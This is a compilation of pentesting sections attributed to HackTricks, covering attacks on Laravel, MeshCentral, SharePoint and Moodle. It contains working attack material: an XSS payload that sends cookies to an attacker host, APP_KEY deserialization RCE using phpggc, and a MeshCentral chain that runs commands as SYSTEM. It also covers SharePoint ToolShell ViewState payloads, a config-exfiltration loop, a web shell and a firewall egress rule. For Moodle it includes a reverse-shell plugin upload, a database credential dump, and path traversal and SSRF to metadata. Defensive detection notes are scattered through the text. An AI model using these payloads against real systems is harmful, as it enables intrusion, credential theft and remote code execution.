In an affected page, the browser decodes `&sol;` as `/` and `&num;` as `#`. A generated resource URL can therefore begin with `//attacker.example/xss.js`, while the fragment hides the remaining path. If this value reaches a `<script src>` attribute, the page loads attacker-controlled JavaScript and the issue becomes XSS; other resource attributes may enable related content injection. .png>) Apply context-appropriate output encoding to dynamic values placed in HTML attributes. For a URL embedded in an attribute, OWASP recommends URL encoding followed by HTML-attribute encoding; using a fixed, trusted resource base also avoids deriving an origin from request-controlled path data.

> Source: HackTricks

---

## APP_KEY & Encryption internals (Laravel >=5.6)

Laravel uses AES-256-CBC (or GCM) with HMAC integrity under the hood (`Illuminate\Encryption\Encrypter`). The raw ciphertext that is finally **sent to the client** is **Base64 of a JSON object** like:

```json
{ "iv" : "Base64(random 16-byte IV)", "value": "Base64(ciphertext)", "mac" : "HMAC_SHA256(iv||value, APP_KEY)", "tag" : "" // only used for AEAD ciphers (GCM) }
```

`encrypt($value, $serialize=true)` will `serialize()` the plaintext by default, whereas `decrypt($payload, $unserialize=true)` **will automatically `unserialize()`** the decrypted value. Therefore **any attacker that knows the 32-byte secret `APP_KEY` can craft an encrypted PHP serialized object and gain RCE via magic methods (`__wakeup`, `__destruct`, …)**. Minimal PoC (framework ≥9.x):

```php
use Illuminate\Support\Facades\Crypt; $chain = base64_decode('<phpggc-payload>'); // e.g. phpggc Laravel/RCE13 system id -b -f $evil = Crypt::encrypt($chain); // JSON->Base64 cipher ready to paste
```

Inject the produced string into any vulnerable `decrypt()` sink (route param, cookie, session, …).

> Source: HackTricks

---

## CVE-2024-52301 – HTTP argv/env override → auth bypass

When PHP’s `register_argc_argv=On` (typical on many distros), PHP exposes an `argv` array for HTTP requests derived from the query string. Recent Laravel versions parsed these “CLI-like” args and honored `--env=<value>` at runtime. This allows flipping the framework environment for the current HTTP request just by appending it to any URL: - Quick check: - Visit `https://target/?--env=local` or any string and look for environment-dependent changes (debug banners, footers, verbose errors). If the string is reflected, the override is working. - Impact example (business logic trusting a special env): - If the app contains branches like `if (app()->environment('preprod')) { /* bypass auth */ }`, you can authenticate without valid creds by sending the login POST to: - `POST /login?--env=preprod` - Notes: - Works per-request, no persistence. - Requires `register_argc_argv=On` and a vulnerable Laravel version that reads argv for HTTP. - Useful primitive to surface more verbose errors in “debug” envs or to trigger environment-gated code paths. - Mitigations: - Disable `register_argc_argv` for PHP-FPM/Apache. - Upgrade Laravel to ignore argv on HTTP requests and remove any trust assumptions …

> Source: HackTricks

---

## CVE-2025-27515 – Wildcard file validation bypass (`files.*`)

Laravel 10.0–10.48.28, 11.0.0–11.44.0 and 12.0.0–12.1.0 let crafted multipart requests completely skip any rule attached to `files.*` / `images.*`. The parser that expands wildcard keys could be confused with attacker-controlled placeholders (for example, pre-populating `__asterisk__` segments), so the framework would hydrate `UploadedFile` objects without ever running `image`, `mimes`, `dimensions`, `max`, etc. Once a malicious blob lands in `Storage::putFile*` you can pivot to any of the file-upload primitives already listed in HackTricks (web shells, log poisoning, signed job deserialization, …).

> Source: HackTricks

---

## Hunting for the pattern

* Static: `rg -n "files\\.\*" -g"*.php" app/` or inspect `FormRequest` classes for `rules()` returning arrays that contain `files.*`. * Dynamic: hook `Illuminate\Validation\Validator::validate()` via Xdebug or Laravel Telescope in pre-production to log every request that hits the vulnerable rule. * Middleware/route review: endpoints bundling multiple files (avatar importers, document portals, drag-n-drop components) tend to trust `files.*`.

> Source: HackTricks

---

## CVE-2025-47275 – Auth0-PHP CookieStore tag brute-force (affects `auth0/laravel-auth0`)

If the project uses **Auth0** login with the default CookieStore backend and `auth0/auth0-php` < **8.14.0**, the GCM tag on the `auth0` session cookie is short enough to brute-force offline. Capture a cookie, change the JSON payload (e.g., set `"sub":"auth0|admin"` and `app_metadata.roles`), brute-force the tag, and replay it to gain a valid Laravel guard session. Quick checks: `composer.lock` shows `auth0/auth0-php` <8.14.0 and `.env` has `AUTH0_SESSION_STORAGE=cookie`.

> Source: HackTricks

---

## CVE-2025-48490 – `lomkit/laravel-rest-api` validation override

The `lomkit/laravel-rest-api` package before **2.13.0** merges per-action rules incorrectly: later definitions override earlier ones for the same attribute, letting crafted fields skip validation (e.g., overwrite `filter` rules during an `update` action), leading to mass assignment or unvalidated SQL-ish filters. Practical checks: * `composer.lock` lists `lomkit/laravel-rest-api` <2.13.0. * `/_rest/users?filters[0][column]=password&filters[0][operator]==` is accepted instead of rejected, showing filter validation was bypassed.

> Source: HackTricks

---

## .env

Laravel deployments commonly store the `APP_KEY` used for encryption, along with other credentials, in `.env`. A path-traversal or file-disclosure vulnerability may expose it with a path such as `/../.env`. An enabled debug error page may also disclose environment values. Using the secret APP_KEY of Laravel you can decrypt and re-encrypt cookies:

> Source: HackTricks

---

## CVE-2021-3129

This Ignition debug-mode deserialization-to-RCE chain is documented with exploit material in the Ambionics repository.

> Source: HackTricks

---

## Debugging mode

If Laravel is in **debug mode**, error pages may expose **source code**, configuration, and **sensitive data**.\ For example `http://127.0.0.1:8000/profiles`: .png>) This is usually needed for exploiting other Laravel RCE CVEs.

> Source: HackTricks

---

## CVE-2024-13918 / CVE-2024-13919 – reflected XSS in Whoops debug pages

* Affected: Laravel 11.9.0–11.35.1 with `APP_DEBUG=true` (either globally or forced via misconfigured env overrides like CVE-2024-52301). * Primitive: every uncaught exception rendered by Whoops echoes parts of the request/route **without HTML encoding**, so injecting `<img src>` / `<script>` in a route or request parameter yields stored-on-response XSS before authentication. * Impact: steal `XSRF-TOKEN`, leak stack traces with secrets, open a browser-based pivot to hit `_ignition/execute-solution` in victim sessions, or chain with passwordless dashboards that rely on cookies. Minimal PoC:

```php
// blade/web.php (attacker-controlled param reflected) Route::get('/boom/{id}', function ($id) { abort(500); });
```

```bash
curl -sk "https://target/boom/%3Cscript%3Efetch('//attacker/x?c='+document.cookie)%3C/script%3E"
```

Even if debug mode is normally off, forcing an error via background jobs or queue workers and probing the `_ignition/health-check` endpoint often reveals staging hosts that still expose this chain.

> Source: HackTricks

---

## Decrypt Cookie

Decrypt/encrypt cookies helper (Python) ```python import os import json import hashlib import sys import hmac import base64 import string import requests from Crypto.Cipher import AES from phpserialize import loads, dumps #https://gist.github.com/bluetechy/5580fab27510906711a2775f3c4f5ce3 def mcrypt_decrypt(value, iv): global key AES.key_size = [len(key)] crypt_object = AES.new(key=key, mode=AES.MODE_CBC, IV=iv) return crypt_object.decrypt(value) def mcrypt_encrypt(value, iv): global key AES.key_size = [len(key)] crypt_object = AES.new(key=key, mode=AES.MODE_CBC, IV=iv) return crypt_object.encrypt(value) def decrypt(bstring): global key dic = json.loads(base64.b64decode(bstring).decode()) mac = dic['mac'] value = bytes(dic['value'], 'utf-8') iv = bytes(dic['iv'], 'utf-8') if mac == hmac.new(key, iv+value, hashlib.sha256).hexdigest(): return mcrypt_decrypt(base64.b64decode(value), base64.b64decode(iv)) #return loads(mcrypt_decrypt(base64.b64decode(value), base64.b64decode(iv))).decode() return '' def encrypt(string): global key iv = os.urandom(16) #string = dumps(string) padding = 16 - len(string) % 16 string += bytes(chr(padding) * padding, 'utf-8') value = …
```

> Source: HackTricks

---

## Fingerprinting & exposed dev endpoints

Quick checks to identify a Laravel stack and dangerous dev tooling exposed in production: - `/_ignition/health-check` → Ignition present (debug tool used by CVE-2021-3129). If reachable unauthenticated, the app may be in debug or misconfigured. - `/_debugbar` → Laravel Debugbar assets; often indicates debug mode. - `/telescope` → Laravel Telescope (dev monitor). If public, expect broad information disclosure and possible actions. - `/horizon` → Queue dashboard; version disclosure and sometimes CSRF-protected actions. - `X-Powered-By`, cookies `XSRF-TOKEN` and `laravel_session`, and Blade error pages also help fingerprint.

```bash
# Nuclei quick probe nuclei -nt -u https://target -tags laravel -rl 30 # Manual spot checks for p in _ignition/health-check _debugbar telescope horizon; do curl -sk https://target/$p | head -n1; done
```

> Source: HackTricks

---

## Mass APP_KEY discovery via cookie brute-force

Because every fresh Laravel response sets at least one encrypted cookie (`XSRF-TOKEN` and usually `laravel_session`), **public internet scanners (Shodan, Censys, …) leak millions of ciphertexts** that can be attacked offline. Key findings of the research published by Synacktiv (2024-2025): * Dataset July 2024 » 580 k tokens, **3.99 % keys cracked** (≈23 k) * Dataset May 2025 » 625 k tokens, **3.56 % keys cracked** * >1 000 servers still vulnerable to legacy CVE-2018-15133 because tokens directly contain serialized data. * Huge key reuse – the Top-10 APP_KEYs are hard-coded defaults shipped with commercial Laravel templates (UltimatePOS, Invoice Ninja, XPanel, …). The private Go tool **nounours** pushes AES-CBC/GCM brute-force throughput to about 1.5 billion attempts per second, reducing full-dataset cracking to under two minutes.

> Source: HackTricks

---

## laravel-crypto-killer 🧨

[laravel-crypto-killer](https://github.com/synacktiv/laravel-crypto-killer) automates the process and adds a convenient **brute-force** mode:

```bash
# Encrypt a phpggc chain with a known APP_KEY laravel_crypto_killer.py encrypt -k "base64:<APP_KEY>" -v "$(phpggc Laravel/RCE13 system id -b -f)" # Decrypt a captured cookie / token laravel_crypto_killer.py decrypt -k <APP_KEY> -v <cipher> # Try a word-list of keys against a token (offline) laravel_crypto_killer.py bruteforce -v <cipher> -kf appkeys.txt
```

The script transparently supports both CBC and GCM payloads and re-generates the HMAC/tag field.

> Source: HackTricks

---

## Agent impersonation from a low-privileged host

If you compromise a managed endpoint, check whether local users can read MeshCentral enrollment material. In the public advisory chain, **low-privileged Windows users** could read `MeshAgent.msh` and `MeshAgent.db`, which exposed enough data to impersonate the enrolled node: - Server URL / WebSocket endpoint - MeshID / ServerID / NodeID - Agent certificate and private key material Typical extraction flow:

```bash
uv run extract_agent_identity.py /path/to/MeshCentral/ -o client.json uv run rogue_agent.py -s mesh.lab.local --identity client.json
```

This is a useful pattern beyond MeshCentral: whenever an RMM/MDM agent stores **tenant identifiers**, **node identity**, or **client certificates/keys** in locally readable files, a local foothold may be enough to **re-register or impersonate** the device remotely.

> Source: HackTricks

---

## Agent-submitted metadata rendered in the admin UI

Do not limit testing to normal dashboard users. MeshCentral agents submit host metadata that is later rendered to administrators, so fields such as **device name**, **OS description**, **volume labels**, **sensor names**, or similar agent-fed attributes should be treated as **stored XSS candidates**. In the published 2026 chain, a rogue/compromised agent injected HTML/JS into `osdesc` inside the `coreinfo` message. When an admin opened the device details panel, the payload executed in the admin origin.

> Source: HackTricks

---

## Mitigation / detection notes

- **Upgrade MeshCentral to 1.1.60 or later**. Publicly documented affected versions are **below 1.1.60**. - Defenders should review MeshCentral logs for: - unexpected `runcommands` - suspicious `runAsUser:0` - one admin session enumerating many nodes immediately before command dispatch - demo artifacts such as `whoami > C:\\pwned.txt`

> Source: HackTricks

---

## MeshCentral — Overview

**MeshCentral** is a self-hosted remote monitoring / device management platform that mixes an **admin web UI** with **agent-facing WebSocket endpoints**. During a pentest, treat it as both a **web target** and an **RMM control plane**: a single browser-side bug in the dashboard can become **fleet-wide command execution** because the product already exposes legitimate remote execution features. Relevant endpoints from the public exploit chain: - Admin UI: `https://<target>/` - Agent channel: `wss://<target>/agent.ashx` - Admin control channel: `wss://<target>/control.ashx` If you identify MeshCentral, review the generic [XSS](../../pentesting-web/xss-cross-site-scripting/README.md) and [WebSocket Attacks](../../pentesting-web/websocket-attacks.md) pages, then test how **agent-controlled metadata** reaches the UI and how the UI talks to privileged WebSocket APIs.

> Source: HackTricks

---

## Stored XSS -> privileged WebSocket API abuse

The important escalation is not the alert box. The key trick is that **same-origin JavaScript executing in the MeshCentral admin console can open the privileged WebSocket API with the victim admin session automatically attached by the browser**. Minimal browser primitive:

```javascript
const ws = new WebSocket(location.origin.replace(/^http/, 'ws') + '/control.ashx')
```

From there, the published chain waited for `serverinfo`, enumerated nodes, and then used the built-in remote execution action:

```javascript
ws.send(JSON.stringify({action:'nodes',responseid:'poc'})) ws.send(JSON.stringify({ action:'runcommands', nodeids:[nodeId], type:0, cmds:'whoami > C:\\pwned.txt', runAsUser:0, responseid:'rce-'+nodeId }))
```

Important fields: - `action:'nodes'`: enumerate devices visible to the admin session - `action:'runcommands'`: dispatch remote commands through the management plane - `type:0`: `cmd` / shell - `type:2`: PowerShell - `runAsUser:0`: request execution as **SYSTEM/root** This is the general RMM/MDM lesson: **stored XSS in a management console is often equivalent to authenticated API abuse and remote code execution** because the platform already exposes privileged operator …

> Source: HackTricks

---

## Microsoft SharePoint – Pentesting & Exploitation

> Microsoft SharePoint (on-premises) is built on top of ASP.NET/IIS. Most of the classic web attack surface (ViewState, Web.Config, web shells, etc.) is therefore present, but SharePoint also ships with hundreds of proprietary ASPX pages and web services that dramatically enlarge the exposed attack surface. This page collects practical tricks to enumerate, exploit and persist inside SharePoint environments with emphasis on the 2025 exploit chain disclosed by Unit42 (CVE-2025-49704/49706/53770/53771).

> Source: HackTricks

---

## Quick enumeration

```
# favicon hash and keywords curl -s https://<host>/_layouts/15/images/SharePointHome.png curl -s https://<host>/_vti_bin/client.svc | file - # returns WCF/XSI # version leakage (often in JS) curl -s https://<host>/_layouts/15/init.js | grep -i "spPageContextInfo" # interesting standard paths /_layouts/15/ToolPane.aspx # vulnerable page used in 2025 exploit chain /_vti_bin/Lists.asmx # legacy SOAP service /_catalogs/masterpage/Forms/AllItems.aspx # enumerate sites & site-collections (requires at least Anonymous) python3 Office365-ADFSBrute/SharePointURLBrute.py -u https://<host>
```

> Source: HackTricks

---

## 2025 exploit chain (a.k.a. “ToolShell”)

CISA's technical analysis documents ToolShell exploitation artifacts and detection guidance that can be used to reproduce indicators safely in an authorized lab. For exploit internals, the Securelist analysis walks through `ToolPane.aspx`, the relevant SharePoint code path, and observed payload behavior. Prefer validated analyses over speculative GitHub repositories: Eye Security explicitly removed links to unverified ToolShell PoCs, noting that the effective chain does not require a file write.

> Source: HackTricks

---

## CVE-2025-49704 – Code Injection on ToolPane.aspx

`/_layouts/15/ToolPane.aspx?PageView=…&DefaultWebPartId=<payload>` allows arbitrary *Server-Side Include* code to be injected in the page which is later compiled by ASP.NET. An attacker can embed C# that executes `Process.Start()` and drop a malicious ViewState.

> Source: HackTricks

---

## CVE-2025-49706 – Improper Authentication Bypass

The same page trusts the **X-Forms_BaseUrl** header to determine the site context. By pointing it to `/_layouts/15/`, MFA/SSO enforced at the root site can be bypassed **unauthenticated**.

> Source: HackTricks

---

## CVE-2025-53770 – Unauthenticated ViewState Deserialization → RCE

Once the attacker controls a gadget in `ToolPane.aspx` they can post an **unsigned** (or MAC-only) `__VIEWSTATE` value that triggers .NET deserialization inside *w3wp.exe* leading to code execution. If signing is enabled, steal the **ValidationKey/DecryptionKey** from any `web.config` (see 2.4) and forge the payload with *ysoserial.net* or *ysodom*:

```
ysoserial.exe -g TypeConfuseDelegate -f Json.Net -o raw -c "cmd /c whoami" | ViewStateGenerator.exe --validation-key <hex> --decryption-key <hex> -o payload.txt
```

For an in-depth explanation on abusing ASP.NET ViewState read:

> Source: HackTricks

---

## CVE-2025-53771 – Path Traversal / web.config Disclosure

Sending a crafted `Source` parameter to `ToolPane.aspx` (e.g. `../../../../web.config`) returns the targeted file, allowing leakage of: * `<machineKey validationKey="…" decryptionKey="…">` ➜ forge ViewState / ASPXAUTH cookies * connection strings & secrets.

> Source: HackTricks

---

## ToolShell workflow observed in Ink Dragon intrusions

Check Point mapped how Ink Dragon operationalised the ToolShell chain months before Microsoft shipped fixes: * **Header spoofing for auth bypass** – the actor sends POSTs to `/_layouts/15/ToolPane.aspx` with `Referer: https://<victim>/_layouts/15/` plus a fake `X-Forms_BaseUrl`. Those headers convince SharePoint that the request originates from a trusted layout and completely skip front-door authentication (CVE-2025-49706/CVE-2025-53771). * **Serialized gadget in the same request** – the body includes attacker-controlled ViewState/ToolPart data that reaches the vulnerable server-side formatter (CVE-2025-49704/CVE-2025-53770). The payload is usually a ysoserial.net chain that runs inside `w3wp.exe` without ever touching disk. * **Internet-scale scanning** – telemetry from July 2025 shows them enumerating every reachable `/_layouts/15/ToolPane.aspx` endpoint and replaying a dictionary of leaked `<machineKey>` pairs. Any site that copied a sample `validationKey` from documentation can be compromised even if it is otherwise fully patched (see the ViewState page for the signing workflow). * **Immediate staging** – successful exploitation drops a loader or PowerShell stager that: (1) …

> Source: HackTricks

---

## Exfiltrate every *.config* file (variation-1)

```
cmd.exe /c for /R C:\inetpub\wwwroot %i in (*.config) do @type "%i" >> "C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\16\TEMPLATE\LAYOUTS\debug_dev.js"
```

The resulting `debug_dev.js` can be downloaded anonymously and contains **all** sensitive configuration.

> Source: HackTricks

---

## Deploy a Base64-encoded ASPX web shell (variation-2)

```
powershell.exe -EncodedCommand <base64>
```

Decoded payload example (shortened):

```csharp
<%@ Page Language="C#" %> <%@ Import Namespace="System.Security.Cryptography" %> <script runat="server"> protected void Page_Load(object sender, EventArgs e){ Response.Write(MachineKey.ValidationKey); // echo secrets or invoke cmd } </script>
```

Written to:

```
C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\16\TEMPLATE\LAYOUTS\spinstall0.aspx
```

The shell exposes endpoints to **read / rotate machine keys** which allows forging ViewState and ASPXAUTH cookies across the farm.

> Source: HackTricks

---

## Obfuscated variant (variation-3)

Same shell but: * dropped under `...\15\TEMPLATE\LAYOUTS\` * variable names reduced to single letters * `Thread.Sleep(<ms>)` added for sandbox-evasion & timing-based AV bypass.

> Source: HackTricks

---

## AK47C2 multi-protocol backdoor & X2ANYLOCK ransomware (observed 2025-2026)

Recent incident-response investigations (Unit42 “Project AK47”) show how attackers leverage the ToolShell chain **after initial RCE** to deploy a dual-channel C2 implant and ransomware in SharePoint environments:

> Source: HackTricks

---

## AK47C2 – `dnsclient` variant

* Hard-coded DNS server: `10.7.66.10` communicating with authoritative domain `update.updatemicfosoft.com`. * Messages are JSON objects XOR-encrypted with the static key `VHBD@H`, hex-encoded and embedded as **sub-domain labels**.

```json
{"cmd":"<COMMAND>","cmd_id":"<ID>"}
```

* Long queries are chunked and prefixed with `s`, then re-assembled server-side. * Server replies in TXT records carrying the same XOR/hex scheme:

```json
{"cmd":"<COMMAND>","cmd_id":"<ID>","type":"result","fqdn":"<HOST>","result":"<OUTPUT>"}
```

* Version 202504 introduced a simplified format `<COMMAND>::<SESSION_KEY>` and chunk markers `1`, `2`, `a`.

> Source: HackTricks

---

## AK47C2 – `httpclient` variant

* Re-uses the exact JSON & XOR routine but sends the hex blob in the **HTTP POST body** via `libcurl` (`CURLOPT_POSTFIELDS`, etc.). * Same task/result workflow allowing: * Arbitrary shell command execution. * Dynamic sleep interval and kill-switch instructions.

> Source: HackTricks

---

## X2ANYLOCK ransomware

* 64-bit C++ payload loaded through DLL side-loading (see below). * Employs AES-CBC for file data + RSA-2048 to wrap the AES key, then appends the extension `.x2anylock`. * Recursively encrypts local drives and discovered SMB shares; skips system paths. * Drops clear-text note `How to decrypt my data.txt` embedding a static **Tox ID** for negotiations. * Contains an internal **kill-switch**:

```c
if (file_mod_time >= "2026-06-06") exit(0);
```

> Source: HackTricks

---

## Turning SharePoint loot into lateral movement

* **Decrypt every protected section** – once seated on the web tier, abuse `aspnet_regiis.exe -px "connectionStrings" C:\\temp\\conn.xml -pri` (or `-px "appSettings"`) to dump the clear-text secrets hiding behind `<connectionStrings configProtectionProvider="RsaProtectedConfigurationProvider">`. Ink Dragon repeatedly harvested SQL logins, SMTP relays and custom service credentials this way. * **Recycle app-pool accounts across farms** – many enterprises reuse the same domain account for `IIS APPPOOL\SharePoint` on every front-end. After decrypting `identity impersonate="..."` blocks or reading `ApplicationHost.config`, test the credential over SMB/RDP/WinRM to every sibling server. In multiple incidents the account was also a local administrator, allowing `psexec`, `sc create`, or scheduled-task staging without triggering password sprays. * **Abuse leaked `<machineKey>` values internally** – even if the internet perimeter gets patched, reusing the same `validationKey`/`decryptionKey` allows lateral ViewState exploitation between internal SharePoint zones that trust each other.

> Source: HackTricks

---

## Persistence patterns witnessed in 2025 intrusions

* **Scheduled tasks** – a one-shot task named `SYSCHECK` (or other health-themed names) is created with `/ru SYSTEM /sc once /st <hh:mm>` to bootstrap the next-stage loader (commonly a renamed `conhost.exe`). Because it is run-once, telemetry often misses it unless historic task XML is preserved. * **Masqueraded services** – services such as `WindowsTempUpdate`, `WaaSMaintainer`, or `MicrosoftTelemetryHost` are installed via `sc create` pointing at the sideloading triad directory. The binaries keep their original AMD/Realtek/NVIDIA signatures but are renamed to match Windows components; comparing the on-disk name with the `OriginalFileName` PE field is a quick integrity check.

> Source: HackTricks

---

## Host firewall downgrades for relay traffic

Ink Dragon routinely adds a permissive outbound rule that masquerades as Defender maintenance so ShadowPad/FinalDraft traffic can exit on any port:

```cmd
netsh advfirewall firewall add rule name="Microsoft MsMpEng" dir=out action=allow program="C:\ProgramData\Microsoft\Windows Defender\MsMpEng.exe" enable=yes profile=any
```

Because the rule is created locally (not via GPO) and uses the legitimate Defender binary as `program=`, most SOC baselines ignore it, yet it opens **Any ➜ Any** egress.

> Source: HackTricks

---

## BDC model metadata as a .NET object-construction sink

SharePoint Business Data Connectivity (BDC) models can act as XML object-graph descriptions rather than passive database schemas. A `TypeDescriptor` can name a .NET type and contain nested descriptors for its fields or properties. Older BDC research already showed that trusting model-defined method parameter types can expose attacker-controlled `XmlSerializer` streams, so `.bdcm` upload and execution permissions form a security boundary.

> Source: HackTricks

---

## Unrestricted type resolution and reflective property assignment

For a `Database` LOB system, `DbTypeReflector.ResolveDotNetType()` sends names shorter than 15 characters through a limited base resolver, but passes names of 15 or more characters directly to `Type.GetType(name, throwOnError: true)`. Without an assembly/type allowlist, an assembly-qualified `TypeName` can therefore select classes available in the Global Assembly Cache. `DotNetTypeReflector.Instantiate()` then recursively constructs the nested descriptors, converts their default values, and assigns them through reflection. The important audit primitive is **attacker-selected type + recursive construction + reflected property setters**, even when no conventional formatter is present. A property assignment may execute code rather than only store data. The `ObjectDataProvider` chain uses a nested `ProcessStartInfo` and `Process`; setting `ObjectInstance` refreshes the provider and invokes the method selected by `MethodName` on that object. The generic gadget internals are described on the [.NET deserialization page](../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md). ```csharp var odp = new ObjectDataProvider { …
```

> Source: HackTricks

---

## Store first, materialize later

Uploading the model only stores the graph. A useful trigger must reach default-value construction: a Client Object Model request containing `FindSpecificDefault` calls `CreateDefaultParameterInstancesInternal` and eventually `DotNetTypeReflector.Instantiate()`, so the dangerous setter runs before a useful database result is required. A compact request sequence is:

```http
POST /_api/web/folders {"__metadata":{"type":"SP.Folder"},"ServerRelativeUrl":"BusinessDataMetadataCatalog"} POST /_api/web/GetFolderByServerRelativeUrl('BusinessDataMetadataCatalog')/Files/add(url='model.bdcm',overwrite=true) POST /_vti_bin/client.svc/ProcessQuery ... <Method Name="FindSpecificDefault" ... />
```

These requests normally require an authorized identity and a valid `X-RequestDigest`; an independent authentication bypass that supplies the Bearer token and digest converts the post-authentication primitive into an unauthenticated chain. Do not assume one LOB type or gadget. An independent chain used a `DotNetAssembly` LOB to resolve and instantiate `System.Web.UI.LosFormatter`, then invoked its `Deserialize` instance method with a model-supplied default value. This demonstrates that the durable issue …

> Source: HackTricks

---

## Detection pivots

Correlate the following server, proxy, and endpoint signals rather than matching only one payload family: - Creation of `BusinessDataMetadataCatalog`, followed by a `.bdcm` upload through `/_api/web/GetFolderByServerRelativeUrl(...)/Files/add`. - `/_vti_bin/client.svc/ProcessQuery` bodies containing BDC entity identities and methods such as `FindSpecificDefault`. - Unexpected assembly-qualified `TypeName` values, especially references to `ObjectDataProvider`, `System.Diagnostics.Process`, `ProcessStartInfo`, or `LosFormatter`. - Unusual child processes of SharePoint's `w3wp.exe`; keep this process-tree signal even when the model uses a different LOB or gadget.

> Source: HackTricks

---

## Crafted `.mbz` backup `contenthash` path traversal

On versions fixed in **5.2.1 / 5.1.5 / 5.0.8 / 4.5.12**, a user who can restore course backups can turn a file record in `files.xml` into a server-side file-read primitive. Moodle used the attacker-controlled `contenthash` both to calculate the path below the extracted backup's `files/` directory and as the final path component, without first requiring a 40-character lowercase SHA-1. Starting the value with `..` therefore escapes the extraction directory; the selected local file is then copied into Moodle's file pool as the restored resource. A practical test starts from a legitimate backup containing a downloadable **File** resource, so its file record and activity mappings are already valid:

```bash
file course.mbz mkdir mbz && bsdtar -xf course.mbz -C mbz rg -n '<contenthash>' mbz/files.xml # Replace the contenthash of the chosen downloadable file record with, for example: # <contenthash>../../../../../../../../../../../../etc/passwd</contenthash> (cd mbz && zip -qr ../crafted.mbz .)
```

Upload `crafted.mbz` through `/backup/restorefile.php`, complete the restore, and download the restored File resource. The traversal depth only needs to be large enough to reach the filesystem …

> Source: HackTricks

---

## Automatic Scans

Automatic scanners are primarily useful for fingerprinting. Confirm their version candidates manually, then compare the installed core and plugins with both Moodle's official security announcements and a package-oriented vulnerability tracker such as Snyk.

> Source: HackTricks

---

## CVEs

Automatic tools are mostly useful for **fingerprinting**. They are usually **not enough to prove exploitability** on modern Moodle deployments, so verify findings manually and cross-check the version against Moodle's official security announcements.

> Source: HackTricks

---

## badmoodle

```bash
git clone https://github.com/cyberaz0r/badmoodle cd badmoodle && pip3 install -r requirements.txt ./badmoodle.py -u https://moodle.example.com/<moodle_path>/ -l 3 -s -o badmoodle.json
```

`badmoodle` is useful when you want more than plain version detection: level 2/3 checks also use 404-page fingerprinting, hash comparison, and plugin/theme enumeration, and the project includes community vulnerability modules.

> Source: HackTricks

---

## moodlescan

The community `moodlescan` project uses version artifacts and its own vulnerability database; refresh that database before scanning.

```bash
# Install from https://github.com/inc0d3/moodlescan python3 moodlescan.py -a # Refresh vuln/version DB first python3 moodlescan.py -k -r -u http://moodle.example.com/<moodle_path>/ Version 0.8 - May/2021 ............................................................................................................. By Victor Herrera - supported by www.incode.cl ............................................................................................................. Getting server information http://moodle.schooled.htb/moodle/ ... server : Apache/2.4.46 (FreeBSD) PHP/7.4.15 x-powered-by : PHP/7.4.15 x-frame-options : sameorigin last-modified : Wed, 07 Apr 2021 21:33:41 GMT Getting moodle version... Version found via /admin/tool/lp/tests/behat/course_competencies.feature : Moodle v3.9.0-beta Searching vulnerabilities... Vulnerabilities found: 0 Scan completed.
```

> Source: HackTricks

---

## Manual Enumeration

A lot of Moodle recon still comes from files that should not be world-readable but often are:

```bash
curl -sk https://moodle.example.com/<moodle_path>/README.txt curl -sk https://moodle.example.com/<moodle_path>/lib/upgrade.txt | head curl -sk https://moodle.example.com/<moodle_path>/composer.lock | head curl -sk https://moodle.example.com/<moodle_path>/admin/tool/lp/tests/behat/course_competencies.feature | head curl -sk https://moodle.example.com/<moodle_path>/question/upgrade.txt | head
```

Interesting targets during recon: - `README.txt`, `lib/upgrade.txt`, `question/upgrade.txt`, `composer.lock`, `composer.json`, and `admin/environment.xml` frequently leak enough metadata to fingerprint the exact branch. - `tests/behat/*.feature` files can disclose features, plugins, and sometimes a very precise version fingerprint (this is exactly what `moodlescan` abuses). - Once you know the branch, enumerate only the plugins/themes really present under `/mod/`, `/blocks/`, `/theme/`, `/auth/`, and `/local/` instead of spraying generic Moodle CVEs.

> Source: HackTricks

---

## Dump credentials from the database

```bash
/usr/local/bin/mysql -u <username> --password=<password> -e "use moodle; select email,username,password from mdl_user; exit"
```

> Source: HackTricks

---

## Plugin upload (manager/admin)

If your account has the `moodle/site:config` capability and plugin installation is enabled, open **Site administration** and use the plugin installer. The standard Manager role does not necessarily have this capability, so test effective permissions instead of relying only on the displayed role name. .png>) On older branches, this was sometimes reachable from a teacher account by chaining the course-enrolment privilege escalation into manager permissions and then enabling plugin installation. If you can reach the plugin installer, upload a malicious plugin. For example, you can use the following ZIP that contains the classic pentestmonkey PHP reverse shell (decompress it first, change the IP/port, and compress it again): moodle-rce-plugin.zip You can also use [https://github.com/HoangKien1020/Moodle_RCE](https://github.com/HoangKien1020/Moodle_RCE) to get a regular PHP shell controlled with the `cmd` parameter. After installation, trigger the payload at:

```bash
http://domain.com/<moodle_path>/blocks/rce/lang/en/block_rce.php?cmd=id
```

> Source: HackTricks

---

## SSRF

In 2025, Quarkslab showed that Moodle's URL fetching logic could be abused for **authenticated SSRF** because the host/IP allowlist check and the final `curl_exec()` request do **not** necessarily use the same DNS resolution result. This enables a classic **TOC/TOU DNS-rebinding** bypass of Moodle's IP blocklist. Interesting attacker-controlled entry points mentioned in the research: - **Calendar subscriptions** via `calendar/import.php` - **File picker URL downloader**, where Moodle first fetches an attacker HTML page and then downloads the embedded image URLs Practical takeaways: - The primitive is especially interesting for reaching `localhost` or internal web apps over **HTTP/HTTPS on ports 80/443**. - If the Moodle server runs in a cloud environment with **IMDSv1** enabled, SSRF may be enough to steal instance metadata and pivot further. For generic bypasses and cloud pivots, check [the SSRF page](../../pentesting-web/ssrf-server-side-request-forgery/README.md) and [these cloud SSRF tricks](../../pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf.md). - When testing the file picker path, serving an attacker-controlled HTML page with embedded `img` tags is enough to …

> Source: HackTricks

---

## IPv4-mapped IPv6 blocklist bypass

A separate URL-downloader bypass fixed in **5.2.2 / 5.1.6 / 5.0.9 / 4.5.13** abused IPv4-mapped IPv6 literals. Vulnerable versions compared an address such as `::ffff:127.0.0.1` against IPv6 rules without also applying the equivalent IPv4 rule (for example `127.0.0.0/8`). Consequently, the URL downloader could accept a blocked IPv4 destination written in mapped form. Try mapped literals anywhere you control a URL-fetching input (especially the file-picker URL downloader):

```bash
# Loopback, RFC1918 and link-local/metadata examples. -g disables curl URL globbing. curl -g 'http://[::ffff:127.0.0.1]/' curl -g 'http://[::ffff:10.0.0.10]/' curl -g 'http://[::ffff:169.254.169.254]/latest/meta-data/'
```

This is a representation mismatch, not DNS rebinding: the destination is an IPv6 literal whose last 32 bits encode an IPv4 address. The patch normalizes mapped addresses and tests the unwrapped IPv4 value against exact-address, range, and CIDR block rules.

